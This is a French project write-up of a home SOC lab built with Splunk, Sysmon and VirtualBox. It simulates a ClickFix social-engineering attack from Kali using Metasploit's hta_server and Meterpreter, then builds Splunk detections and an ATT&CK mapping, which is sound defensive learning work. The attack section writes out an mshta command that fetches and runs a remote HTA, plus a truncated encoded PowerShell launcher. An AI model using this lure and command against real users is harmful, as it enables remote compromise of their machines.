# SOC Lab (Splunk) — Documentation du projet

*Labo de sécurité personnel monté en local avec VirtualBox, dans le cadre d’une reconversion vers la cybersécurité (orientation SOC junior / pentest).*

## 1. Objectif du projet

Comprendre le fonctionnement d’un SOC de bout en bout : construire une infrastructure réseau isolée, déployer un SIEM (Splunk), collecter des journaux Windows et Sysmon, puis simuler des attaques depuis une machine Kali pour écrire des détections et les relier à des techniques MITRE ATT&CK.

L’objectif n’est pas de produire un lab parfait du premier coup, mais de documenter aussi les problèmes rencontrés et leur résolution : c’est souvent plus parlant en entretien qu’une installation qui s’est déroulée sans accroc.

## 2. Architecture réseau

### Réseau NAT VirtualBox

- **Nom** : `SOC-Lab`
- **Plage** : `10.10.10.0/24`
- **DHCP** : désactivé — toutes les machines sont en IP statique
- **Passerelle** : `10.10.10.1`
- **DNS** : `1.1.1.1`

### Machines virtuelles

| Machine | Rôle | OS | IP |
| --- | --- | --- | --- |
| SRV-SOC | Serveur SIEM (Splunk) | Ubuntu Server 26.04 | 10.10.10.10 |
| Analyst | Poste analyste / consultation Splunk | Ubuntu Desktop 26.04 | 10.10.10.11 |
| Windows | Machine victime | Windows 11 | 10.10.10.12 |
| Kali Linux | Machine attaquante | Kali Linux | 192.168.1.33 (réseau ext) |

![](images/image-2a991f0118789d12.png)

*Figure. Organisation du SIEM : SRV-SOC (serveur Splunk) qui récupère les logs venant de Windows (victime) qui est attaqué par Kali*

![Gestionnaire de réseau NAT VirtualBox](images/image-e51636ea3936a742.png)

*Figure. Gestionnaire de réseau NAT VirtualBox — SOC-Lab, 10.10.10.0/24, DHCP désactivé*

![Liste des VM dans VirtualBox](images/image-3694327df3953682.png)

*Figure. Liste des VM dans VirtualBox avec leurs ressources*

### Choix de design

- **Réseau NAT plutôt que NAT simple** : permet aux VM de communiquer entre elles tout en gardant un accès Internet, contrairement au mode NAT standard qui isole chaque VM.
- **IP statiques plutôt que DHCP** : plus simple à documenter et reproductible, et évite les surprises si une VM change d’adresse entre deux démarrages.
- **Accès à distance via SSH** : redirection de port configurée sur le Réseau NAT (hôte `127.0.0.1:2222` → `10.10.10.10:22`) pour administrer SRV-SOC depuis un terminal Windows qui s’adapte à sa fenêtre.

### Problèmes rencontrés

- **VM sans disque dur** : la VM Analyste avait été recréée sans disque associé, provoquant un démarrage sur l’ISO d’installation plutôt que sur le système installé (écran “login incorrect”). Résolu en réinstallant complètement la VM avec un disque dynamique de 25-30 Go.
- **Écran de connexion figé (clavier/souris non détectés)** : causé par le pilote graphique VMSVGA, incompatible avec le noyau Linux de cette VM (`vmwgfx: unsupported hypervisor`). Résolu en passant le contrôleur graphique sur **VBoxSVGA** (128 Mo de mémoire vidéo, 3D désactivée).
- **Clavier en QWERTY au lieu d’AZERTY** : réglé avec `localectl set-keymap fr` et `localectl set-x11-keymap fr`, puis via les paramètres clavier de GNOME pour la session graphique.

## 3. Installation de Splunk

**SIEM choisi : Splunk Enterprise (licence gratuite, 500 Mo/jour)**, pour sa simplicité d’installation (un seul paquet .deb), son interface web complète dès le départ, et sa forte présence en entreprise.

### Étapes

1. Téléchargement du paquet `.deb` depuis le site Splunk (lien `wget` copié, transfert vers SRV-SOC via `scp`)
2. Installation avec `sudo dpkg -i splunk-*.deb`
3. Premier démarrage et création du compte admin : `sudo /opt/splunk/bin/splunk start --accept-license`
4. Démarrage automatique au boot : `sudo /opt/splunk/bin/splunk enable boot-start`

![Page de téléchargement Splunk](images/image-cfccc53d3ee52f32.png)

*Figure. Page de téléchargement Splunk — version 10.6.2.5, paquet .deb*

![Transfert scp et installation dpkg](images/image-66f90c717e01bf6e.png)

*Figure. Transfert scp réussi puis installation du paquet avec dpkg -i sur SRV-SOC*

![Interface web Splunk](images/image-62c16cb3df10327d.png)

*Figure. Interface web Splunk et ajout de l’adresse de SRV-SOC dans /etc/hosts — écran de connexion et tableau de bord*

### Problèmes rencontrés et résolus

**Disque trop petit (11 Go, 48 % déjà utilisés)** L’installation du paquet Splunk (1,5 Go) a échoué avec `No space left on device`. Résolu en agrandissant le disque virtuel à 40 Go dans VirtualBox, puis en étendant la partition et le volume LVM dans l’OS :

```bash
sudo growpart /dev/sda 3
sudo pvresize /dev/sda3
sudo lvextend -l +100%FREE /dev/mapper/ubuntu--vg-ubuntu--lv
sudo resize2fs /dev/mapper/ubuntu--vg-ubuntu--lv
```

**Splunk refuse de démarrer automatiquement au boot** `enable boot-start` installe un script init.d classique, pas une unité systemd native. Le service échouait avec l’erreur *“Running Splunk Enterprise as root is deprecated”*. Résolu en ajoutant le flag `--run-as-root` à la commande de lancement dans `/etc/init.d/splunk`.

*Remarque pour la suite : en production, Splunk devrait tourner sous un compte de service dédié plutôt qu’en root, pour limiter les privilèges. Choix accepté ici pour simplifier le lab.*

## 4. Collecte de logs

### Universal Forwarder (Windows)

Installé sur la VM Windows, configuré pour envoyer vers `10.10.10.10:9997` (Receiving Indexer sur SRV-SOC).

![Installation du Universal Forwarder](images/image-ec9d80487a4e7ac9.png)

*Figure. Écran d'installation du Universal Forwarder — Receiving Indexer 10.10.10.10:9997*

**Sources collectées** (`inputs.conf`) :

```ini
[WinEventLog://Application]
disabled = 0
index = main

[WinEventLog://System]
disabled = 0
index = main

[WinEventLog://Security]
disabled = 0
index = main

[WinEventLog://Microsoft-Windows-Sysmon/Operational]
disabled = false
index = main
```

### Sysmon

Installé avec la configuration de référence **SwiftOnSecurity** (`sysmonconfig-export.xml`), qui offre une couverture d’événements bien plus riche que la configuration par défaut : création de processus, connexions réseau, modifications de fichiers et de registre, etc.

![Installation de Sysmon réussie](images/image-0edeee655919f8a8.png)

*Figure. Installation de Sysmon réussie — service sysmon64 actif*

![Vérification Sysmon dans Splunk](images/image-4c9b460ba1e900b8.png)

*Figure. Vérification dans Splunk — sourcetype="WinEventLog:Microsoft-Windows-Sysmon/Operational", 2805 événements*

### Problèmes rencontrés et résolus

**Sysmon invisible dans Splunk malgré un service actif** Les journaux Security/System/Application remontaient normalement, mais rien de Sysmon. Le journal applicatif confirmait que Sysmon générait bien des événements (`Get-WinEvent`), et `btool` confirmait que la configuration de l’input était bien chargée. Le log du forwarder a fini par révéler la cause exacte :

```
errorCode=5 (Access Denied)
Could not subscribe to Windows Event Log channel 'Microsoft-Windows-Sysmon/Operational'
```

Le service `SplunkForwarder` tourne sous le compte virtuel `NT SERVICE\SplunkForwarder`, qui n’a par défaut aucun droit de lecture sur ce canal (contrairement aux journaux Windows classiques). Résolu en ajoutant ce compte au groupe **Event Log Readers** (SID universel `S-1-5-32-573`, indépendant de la langue du système) :

```powershell
Add-LocalGroupMember -SID "S-1-5-32-573" -Member "NT SERVICE\SplunkForwarder"
```

Un simple redémarrage du service n’a pas suffi : il a fallu un **redémarrage complet de la VM** pour que le nouveau token de sécurité du compte de service soit effectivement pris en compte.

## 5. Vérification de la collecte

Requêtes SPL de validation :

```spl
index=main host=Windows
sourcetype="WinEventLog:Microsoft-Windows-Sysmon/Operational"
sourcetype="WinEventLog:Microsoft-Windows-Sysmon/Operational" | stats count by EventCode
```

## 6. Scénario d’attaque : ClickFix

**Vecteur** : une page web piège imite une alerte de sécurité, et demande à la victime de copier une commande dans le presse-papiers puis de l’exécuter via `Win+R`. Technique de social engineering en forte hausse, qui contourne la plupart des protections périmétriques car l’exécution part de l’utilisateur lui-même.

**Infrastructure attaquant (Kali)** :

- Module Metasploit `exploit/windows/misc/hta_server`, payload `windows/x64/meterpreter/reverse_tcp`
- Page HTML piège servie en local via `python3 -m http.server`
- Windows Defender désactivé côté victime pour ce test car le payload utilisé est détecté par Windows (choix assumé, Le but n’étant pas de faire de l’EDR evasion)

![Serveur HTA Metasploit démarré](images/image-3dd66ba1d1b9006b.png)

*Figure. Serveur exploit/windows/misc/hta\_server démarré, URL générée http://192.168.1.33:8080/...*

**Déroulement côté victime** :

1. Ouverture de la page piège, clic sur « Copy »
2. `Win+R` → `Ctrl+V` → `Entrée` : exécution de `mshta.exe http://<kali>:8080/<fichier>.hta`
3. `mshta.exe` télécharge et exécute le fichier `.hta`, qui lance un PowerShell encodé en base64
4. Le payload établit une session Meterpreter vers Kali

![Page ClickFix avec la fenêtre Exécuter montrant la commande piégée](images/image-2dfb74d7de471297.png)

*Figure. Page ClickFix côté victime, avec la commande mshta.exe collée dans la fenêtre Exécuter (en bas à gauche)*

![Session Meterpreter ouverte](images/image-765a067b7e8fa6de.png)

*Figure. Session Meterpreter ouverte (WINDOWS\\windows, getuid)*

**Résultat** : accès initial obtenu (`WINDOWS\windows`). Aucune persistance installée, Defender redevenant actif au redémarrage de la VM, ce qui l’aurait rendue inutile.

### Désactivation de Defender — une trace en elle-même

Avant même l’exécution du payload, la désactivation de la protection en temps réel a généré un événement exploitable :

```spl
sourcetype="WinEventLog:Application" EventCode=15 Message="*SNOOZED*"
```

Correspond à la technique **T1562.001 (Impair Defenses)** : en environnement réel, ce type d’événement devrait quasi systématiquement déclencher une investigation, un antivirus ne se désactivant jamais légitimement sans action administrative connue.

![Trace de la désactivation de Defender dans Splunk](images/image-9e382f1733eef298.png)

*Figure. Désactivation de Defender et trace EventCode=15 SNOOZED dans Splunk*

## 7. Détections

### Kill chain complète dans Splunk

Une seule requête reconstitue toute la chaîne, dans l’ordre chronologique :

```spl
sourcetype="WinEventLog:Microsoft-Windows-Sysmon/Operational" (EventCode=1 OR EventCode=3) (Image="*mshta.exe" OR ParentImage="*mshta.exe" OR DestinationPort=4444)
| sort _time
| table _time, EventCode, ComputerName, User, ParentImage, Image, CommandLine, DestinationIp, DestinationPort
```

Séquence observée :

```
08:00:21  explorer.exe   → mshta.exe       "mshta.exe http://192.168.1.33:8080/mljBaikYPwu.hta"
08:00:24  mshta.exe      → powershell.exe  "-nop -w hidden -e aQBm..." (payload encodé)
08:01:03  powershell.exe → connexion réseau sortante
```

![Kill chain complète dans Splunk](images/image-3be5c3331bb8fc56.png)

*Figure. Kill chain complète (14 événements) : explorer.exe → mshta.exe → powershell.exe → connexion réseau*

### Analyse du payload

Le script PowerShell encodé a été décodé avec CyberChef (From Base64 + Decode text UTF-16LE), révélant un chargeur Meterpreter réflectif : décompression en mémoire (`GzipStream`/`MemoryStream`), exécution sans écriture sur disque — une technique d’évasion classique. Combinée à la connexion sortante sur le port 4444 (non standard), cette chaîne constitue un ensemble d’indicateurs fortement évocateur d’une compromission, même sans connaître à l’avance la nature exacte du payload.

![Payload PowerShell décodé via CyberChef](images/image-9c6a7c66f7821b84.png)

*Figure. Décodage du payload PowerShell via CyberChef (chargeur Meterpreter réflectif)*

### Alerte Splunk

Détection sauvegardée en tant qu’alerte (sévérité Critical, ajout automatique à l’historique des alertes déclenchées) :

```spl
sourcetype="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 Image="*mshta.exe" ParentImage="*explorer.exe"
```

![Configuration de l'alerte Splunk en mode Real-time](images/image-4cdf88e3cb3430a6.png)

*Figure. Configuration de l'alerte en mode Real-time (sévérité Critical, Add to Triggered Alerts)*

![Alerte activée dans la liste Splunk](images/image-6c09e1cbcd4c305a.png)

*Figure. Alerte “Suspicious mshta.exe execution from Explorer” activée (Status: Enabled)*

### Mapping MITRE ATT&CK

| Étape | Tactique | Technique | ID |
| --- | --- | --- | --- |
| Désactivation de Windows Defender | Defense Evasion | Impair Defenses: Disable or Modify Tools | T1562.001 |
| Clic ClickFix, exécution de la commande collée | Execution | User Execution: Malicious Link | T1204.001 |
| Lancement de mshta.exe avec URL distante | Execution / Defense Evasion | System Binary Proxy Execution: Mshta | T1218.005 |
| Script PowerShell encodé | Execution | Command and Scripting Interpreter: PowerShell | T1059.001 |
| Chargement réflectif en mémoire | Defense Evasion | Reflective Code Loading | T1620 |
| Connexion sortante vers le C2 (port 4444) | Command and Control | Non-Standard Port | T1571 |
